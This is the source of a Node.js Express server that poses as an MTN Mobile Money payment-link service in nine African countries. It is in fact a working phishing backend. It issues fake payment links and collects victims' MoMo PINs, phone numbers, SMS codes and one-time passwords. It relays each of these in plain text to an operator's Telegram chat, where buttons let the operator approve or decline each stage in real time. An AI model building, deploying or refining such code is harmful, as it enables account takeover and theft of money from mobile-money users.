'use strict';

const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 5000;

/* ============================================================
   Country configuration — 9 MTN markets
   ============================================================ */

const COUNTRIES = {
  UG: {
    code: 'UG', name: 'Uganda', flag: '🇺🇬',
    dial: '+256', currency: 'UGX', lang: 'en',
    phoneRegex: /^256[37]\d{8}$/,
    phonePlaceholder: '0771234567',
    support: '100',
    locale: 'en-UG',
    thousandsSep: ' '
  },
  GH: {
    code: 'GH', name: 'Ghana', flag: '🇬🇭',
    dial: '+233', currency: 'GHS', lang: 'en',
    phoneRegex: /^233[245]\d{8}$/,
    phonePlaceholder: '0241234567',
    support: '100',
    locale: 'en-GH',
    thousandsSep: ','
  },
  CM: {
    code: 'CM', name: 'Cameroon', flag: '🇨🇲',
    dial: '+237', currency: 'XAF', lang: 'fr',
    phoneRegex: /^2376[5-9]\d{7}$/,
    phonePlaceholder: '6 71 23 45 67',
    support: '8787',
    locale: 'fr-CM',
    thousandsSep: ' '
  },
  ZM: {
    code: 'ZM', name: 'Zambia', flag: '🇿🇲',
    dial: '+260', currency: 'ZMW', lang: 'en',
    phoneRegex: /^260[79][567]\d{7}$/,
    phonePlaceholder: '0961234567',
    support: '111',
    locale: 'en-ZM',
    thousandsSep: ','
  },
  RW: {
    code: 'RW', name: 'Rwanda', flag: '🇷🇼',
    dial: '+250', currency: 'RWF', lang: 'en',
    phoneRegex: /^2507[89]\d{7}$/,
    phonePlaceholder: '0781234567',
    support: '111',
    locale: 'en-RW',
    thousandsSep: ','
  },
  BJ: {
    code: 'BJ', name: 'Benin', flag: '🇧🇯',
    dial: '+229', currency: 'XOF', lang: 'fr',
    phoneRegex: /^229(9[67]|6[0-9])\d{6}$/,
    phonePlaceholder: '96 12 34 56',
    support: '111',
    locale: 'fr-BJ',
    thousandsSep: ' '
  },
  CG: {
    code: 'CG', name: 'Congo Brazzaville', flag: '🇨🇬',
    dial: '+242', currency: 'XAF', lang: 'fr',
    phoneRegex: /^2420[5-6]\d{7}$/,
    phonePlaceholder: '06 123 4567',
    support: '111',
    locale: 'fr-CG',
    thousandsSep: ' '
  },
  SS: {
    code: 'SS', name: 'South Sudan', flag: '🇸🇸',
    dial: '+211', currency: 'SSP', lang: 'en',
    phoneRegex: /^2119[27]\d{7}$/,
    phonePlaceholder: '0921234567',
    support: '100',
    locale: 'en-SS',
    thousandsSep: ','
  },
  BW: {
    code: 'BW', name: 'Botswana', flag: '🇧🇼',
    dial: '+267', currency: 'BWP', lang: 'en',
    phoneRegex: /^2677[1-4]\d{6}$/,
    phonePlaceholder: '071234567',
    support: '3999100',
    locale: 'en-BW',
    thousandsSep: ','
  }
};

function getCountry(code) {
  const key = String(code || 'UG').toUpperCase();
  return COUNTRIES[key] || COUNTRIES.UG;
}

/* ============================================================
   Telegram configuration
   ============================================================ */

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_DISABLED  = process.env.TELEGRAM_DISABLED === '1' ||
                           !TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID;

function escHtml(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function formatAmount(amount, currency, country) {
  const n = Number(amount);
  if (!isFinite(n)) return '—';
  const locale = (country && country.locale) || 'en-US';
  try {
    const parts = new Intl.NumberFormat(locale, {
      minimumFractionDigits: 0,
      maximumFractionDigits: 2
    }).format(n);
    const sep = (country && country.thousandsSep) || ',';
    const pretty = parts.replace(/\u202F|\u00A0|,|\./g, sep).replace(/\.0+$/, '');
    return `${currency} ${pretty}`;
  } catch (e) {
    return `${currency} ${n}`;
  }
}

async function sendTelegramMessage(text) {
  if (TELEGRAM_DISABLED) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
    if (!res.ok) console.error('[Telegram] send failed:', res.status, await res.text());
  } catch (e) {
    console.error('[Telegram] network error:', e.message);
  }
}

async function sendTelegramWithButtons(text, tx, step) {
  if (TELEGRAM_DISABLED) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true,
          reply_markup: {
            inline_keyboard: [[
              { text: '✅ Approve', callback_data: `approve:${step}:${tx}` },
              { text: '❌ Decline', callback_data: `decline:${step}:${tx}` }
            ]]
          }
        })
      }
    );
    if (!res.ok) console.error('[Telegram] send-with-buttons failed:', res.status, await res.text());
  } catch (e) {
    console.error('[Telegram] network error:', e.message);
  }
}

async function answerCallback(callbackQueryId, text) {
  if (TELEGRAM_DISABLED) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: callbackQueryId, text })
      }
    );
  } catch (e) {}
}

async function editMessage(chatId, messageId, text) {
  if (TELEGRAM_DISABLED) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          message_id: messageId,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
  } catch (e) {}
}

/* ============================================================
   App setup
   ============================================================ */

app.use(express.json({ limit: '256kb' }));

app.use(express.static(path.join(__dirname, 'public'), {
  extensions: ['html'],
  index: 'admin.html'
}));

/* ============================================================
   In-memory store
   ============================================================ */

const links = new Map();
const flow  = new Map();

const CODE_CHARS = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';

function genCode(len = 9) {
  let out = '';
  for (let i = 0; i < len; i++) out += CODE_CHARS[crypto.randomInt(CODE_CHARS.length)];
  return out;
}

function now() { return Date.now(); }

function isExpired(link) {
  return !!(link && link.expiresAt && now() > link.expiresAt);
}

function shapeForClient(p) {
  const country = getCountry(p.countryCode);
  return {
    ok: true,
    trackingNumber:  p.trackingNumber,
    accountName:     p.accountName,
    accountNumber:   p.accountNumber,
    modeOfPayment:   p.modeOfPayment,
    marketedBy:      p.marketedBy,
    receiptOptional: p.receiptOptional,
    purpose:         p.purpose,
    amount:          p.amount,
    currency:        p.currency,
    countryName:     p.countryName,
    countryCode:     p.countryCode,
    countryFlag:     country.flag,
    dial:            country.dial,
    support:         country.support,
    lang:            p.lang,
    createdAt:       p.createdAt,
    timestamp:       p.timestamp,
    expiresAt:       p.expiresAt,
    expiryHours:     p.expiryHours,
    isAccepted:      !!p.isAccepted,
    isDeclined:      !!p.isDeclined,
    am:  p.amount,
    cur: p.currency,
    rn:  p.accountName,
    an:  p.accountNumber,
    pm:  p.modeOfPayment,
    mk:  p.marketedBy,
    sn:  p.receiptOptional,
    pu:  p.purpose,
    c:   p.countryName,
    cc:  p.countryCode,
    dt:  p.createdAt
  };
}

function getFlow(ref) {
  let f = flow.get(ref);
  if (!f) {
    f = {
      stage: 'pin',
      decision: 'pending',
      otp: null,
      createdAt: now(),
      lastActivityAt: now()
    };
    flow.set(ref, f);
  }
  return f;
}

function requireLiveLink(ref, res) {
  const p = links.get(ref);
  if (!p) { res.status(404).json({ ok: false, error: 'Link not found' }); return null; }
  if (p.isDeclined) { res.status(409).json({ ok: false, error: 'Link declined' }); return null; }
  if (isExpired(p)) { res.status(410).json({ ok: false, error: 'Link expired' }); return null; }
  return p;
}

/* ============================================================
   Healthcheck
   ============================================================ */

app.get('/health', (req, res) => {
  res.json({ ok: true, uptime: process.uptime(), countries: Object.keys(COUNTRIES).length });
});

/* ============================================================
   GET /api/countries
   ============================================================ */

app.get('/api/countries', (req, res) => {
  const out = Object.values(COUNTRIES).map(c => ({
    code: c.code,
    name: c.name,
    flag: c.flag,
    dial: c.dial,
    currency: c.currency,
    lang: c.lang,
    phonePlaceholder: c.phonePlaceholder,
    support: c.support
  }));
  res.json({ ok: true, countries: out });
});

/* ============================================================
   Telegram webhook
   ============================================================ */

app.post('/telegram/webhook', async (req, res) => {
  res.sendStatus(200);

  const update = req.body;
  if (!update || !update.callback_query) return;

  const cq = update.callback_query;
  const data = cq.data || '';
  const msg = cq.message || {};
  const chatId = msg.chat && msg.chat.id;
  const messageId = msg.message_id;

  const parts = data.split(':');
  if (parts.length !== 3) {
    await answerCallback(cq.id, 'Unknown action');
    return;
  }
  const [action, step, tx] = parts;

  const f = flow.get(tx);
  if (!f) {
    await answerCallback(cq.id, 'Payment not found');
    return;
  }

  const originalText = (msg.text || '').trim();
  const stepLabel = step.toUpperCase();

  if (action === 'approve') {
    f.decision = 'approved';
    f.lastActivityAt = now();
    await answerCallback(cq.id, `✅ ${stepLabel} approved`);
    const statusLine = `✅ <b>${stepLabel} approved</b>`;
    const newText = originalText
      ? `${statusLine}\n\n${originalText}`
      : `${statusLine}\nRef: <code>${escHtml(tx)}</code>`;
    await editMessage(chatId, messageId, newText);
    return;
  }

  if (action === 'decline') {
    f.decision = 'declined';
    f.lastActivityAt = now();
    await answerCallback(cq.id, `❌ ${stepLabel} declined`);
    const statusLine = `❌ <b>${stepLabel} declined</b>`;
    const newText = originalText
      ? `${statusLine}\n\n${originalText}`
      : `${statusLine}\nRef: <code>${escHtml(tx)}</code>`;
    await editMessage(chatId, messageId, newText);
    return;
  }

  await answerCallback(cq.id, 'Unknown action');
});

/* ============================================================
   POST /api/links
   ============================================================ */

app.post('/api/links', (req, res) => {
  const b = req.body || {};
  if (!b.accountName || !b.accountNumber || !b.amount) {
    return res.status(400).json({ ok: false, error: 'Missing accountName / accountNumber / amount' });
  }

  const country = getCountry(b.countryCode || 'UG');
  const code = (b.trackingNumber && String(b.trackingNumber).trim().toUpperCase()) || genCode();
  if (links.has(code)) {
    return res.status(409).json({ ok: false, error: 'Reference already exists' });
  }

  const expiryHours = Math.max(1, Math.min(24, parseInt(b.expiryHours, 10) || 6));
  const expiresAt = now() + expiryHours * 60 * 60 * 1000;

  const record = {
    trackingNumber:  code,
    accountName:     String(b.accountName).trim(),
    accountNumber:   String(b.accountNumber).trim(),
    modeOfPayment:   String(b.modeOfPayment || 'MTN MoMo').trim(),
    marketedBy:      String(b.marketedBy || '').trim(),
    receiptOptional: String(b.receiptOptional || '').trim(),
    purpose:         String(b.purpose || '').trim(),
    amount:          Number(b.amount).toFixed(2),
    currency:        country.currency,
    countryName:     country.name,
    countryCode:     country.code,
    lang:            (b.lang === 'fr' || b.lang === 'en') ? b.lang : country.lang,
    createdAt:       new Date().toISOString(),
    timestamp:       b.timestamp || '',
    expiresAt,
    expiryHours,
    isAccepted:      false,
    isDeclined:      false
  };
  links.set(code, record);
  getFlow(code);

  sendTelegramMessage(
    `🆕 <b>New payment link</b>\n` +
    `${country.flag} <b>${escHtml(country.name)}</b>\n` +
    `Ref: <code>${escHtml(code)}</code>\n` +
    `Amount: <b>${escHtml(formatAmount(record.amount, country.currency, country))}</b>\n` +
    `To: ${escHtml(record.accountName)} · ${escHtml(record.accountNumber)}\n` +
    `Purpose: ${escHtml(record.purpose || '—')}\n` +
    `Expires in: ${escHtml(record.expiryHours)}h`
  );

  return res.json({ ok: true, code, expiresAt, countryCode: country.code, currency: country.currency });
});

/* ============================================================
   GET /api/links/:code
   ============================================================ */

app.get('/api/links/:code', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  return res.json(shapeForClient(p));
});

/* ============================================================
   Legacy direct-confirm endpoints
   ============================================================ */

app.post('/api/links/:code/confirm', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  if (p.isDeclined) return res.status(409).json({ ok: false, error: 'Already declined' });
  if (isExpired(p)) return res.status(410).json({ ok: false, error: 'Expired' });

  const country = getCountry(p.countryCode);
  const { phone, pin } = req.body || {};
  const digits = String(phone || '').replace(/\D/g, '');
  if (!country.phoneRegex.test(digits)) {
    return res.status(400).json({ ok: false, error: `Invalid ${country.name} phone number` });
  }
  if (!pin || !/^\d{4}$/.test(String(pin))) return res.status(400).json({ ok: false, error: 'Invalid PIN' });

  p.isAccepted = true;
  p.confirmedAt = new Date().toISOString();
  return res.json({ ok: true, trackingNumber: p.trackingNumber });
});

app.post('/api/links/:code/decline', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  p.isDeclined = true;
  return res.json({ ok: true });
});

/* ============================================================
   /api/mtn/* — PIN → SMS → OTP
   ============================================================ */

app.post('/api/mtn/pin', async (req, res) => {
  const { tx, pin, phone, lang } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  if (!pin || !/^\d{4,6}$/.test(String(pin))) {
    return res.status(400).json({ ok: false, error: 'Invalid PIN' });
  }
  const country = getCountry(p.countryCode);
  const f = getFlow(tx);
  f.stage = 'pin';
  f.decision = 'pending';
  f.lastActivityAt = now();

  await sendTelegramWithButtons(
    `🔓 <b>PIN entered</b>\n` +
    `${country.flag} <b>${escHtml(country.name)}</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `PIN: <b>${escHtml(pin)}</b>\n` +
    `Phone: ${escHtml(phone || '—')}\n` +
    `Amount: <b>${escHtml(formatAmount(p.amount, country.currency, country))}</b>\n` +
    `To: ${escHtml(p.accountName)} · ${escHtml(p.accountNumber)}\n` +
    `Lang: ${escHtml(lang || country.lang)}`,
    tx, 'pin'
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  return res.json({ decision: f ? f.decision : 'inactive' });
});

app.post('/api/mtn/sms', async (req, res) => {
  const { tx, code, message } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  if (!code || String(code).length < 4) {
    return res.status(400).json({ ok: false, error: 'Invalid code' });
  }
  const country = getCountry(p.countryCode);
  const f = getFlow(tx);
  f.stage = 'sms';
  f.decision = 'pending';
  f.lastActivityAt = now();

  await sendTelegramWithButtons(
    `📩 <b>SMS code received</b>\n` +
    `${country.flag} <b>${escHtml(country.name)}</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `Extracted code: <b>${escHtml(code)}</b>\n` +
    `Message: <i>${escHtml(String(message || '').slice(0, 100))}</i>\n` +
    `Amount: <b>${escHtml(formatAmount(p.amount, country.currency, country))}</b>\n` +
    `To: ${escHtml(p.accountName)}`,
    tx, 'sms'
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/sms-status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  if (!f) return res.json({ decision: 'inactive' });
  if (f.decision === 'pending' && now() - f.lastActivityAt > 5 * 60 * 1000) {
    f.decision = 'expired';
  }
  return res.json({ decision: f.decision });
});

app.post('/api/mtn/otp', async (req, res) => {
  const { tx, otp } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  const country = getCountry(p.countryCode);
  const f = getFlow(tx);
  f.stage = 'otp';
  f.decision = 'pending';
  f.lastActivityAt = now();

  await sendTelegramWithButtons(
    `🔢 <b>OTP entered</b>\n` +
    `${country.flag} <b>${escHtml(country.name)}</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `OTP: <b>${escHtml(otp)}</b>\n` +
    `Amount: <b>${escHtml(formatAmount(p.amount, country.currency, country))}</b>\n` +
    `To: ${escHtml(p.accountName)} · ${escHtml(p.accountNumber)}\n` +
    `Sender: ${escHtml(p.marketedBy || 'MTN MoMo')}`,
    tx, 'otp'
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/otp-status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  if (!f) return res.json({ decision: 'inactive' });
  if (f.decision === 'pending' && now() - f.lastActivityAt > 5 * 60 * 1000) {
    f.decision = 'expired';
  }
  return res.json({ decision: f.decision });
});

app.post('/api/mtn/resend', async (req, res) => {
  const { tx, stage } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  if (stage !== 'sms' && stage !== 'otp') {
    return res.status(400).json({ ok: false, error: 'Invalid stage' });
  }
  const p = requireLiveLink(tx, res);
  if (!p) return;
  const country = getCountry(p.countryCode);
  const f = getFlow(tx);
  f.lastActivityAt = now();
  f.decision = 'pending';

  sendTelegramMessage(
    `🔄 <b>Resend requested</b>\n` +
    `${country.flag} <b>${escHtml(country.name)}</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `Stage: ${escHtml(stage)}`
  );

  return res.json({ ok: true });
});

/* ============================================================
   Error handling + fallback
   ============================================================ */

app.use((err, req, res, next) => {
  console.error('[unhandled]', err);
  if (res.headersSent) return next(err);
  res.status(500).json({ ok: false, error: 'Server error' });
});

app.use((req, res) => {
  res.status(404).json({ ok: false, error: 'Not found' });
});

/* ============================================================
   Boot
   ============================================================ */

app.listen(PORT, () => {
  console.log(`MTN MoMo multi-country server listening on http://localhost:${PORT}`);
  console.log(`Supported countries: ${Object.keys(COUNTRIES).join(', ')}`);
  if (TELEGRAM_DISABLED) {
    console.log('[Telegram] Notifications disabled');
  } else {
    console.log(`[Telegram] Notifications enabled → chat ${TELEGRAM_CHAT_ID}`);
  }
});
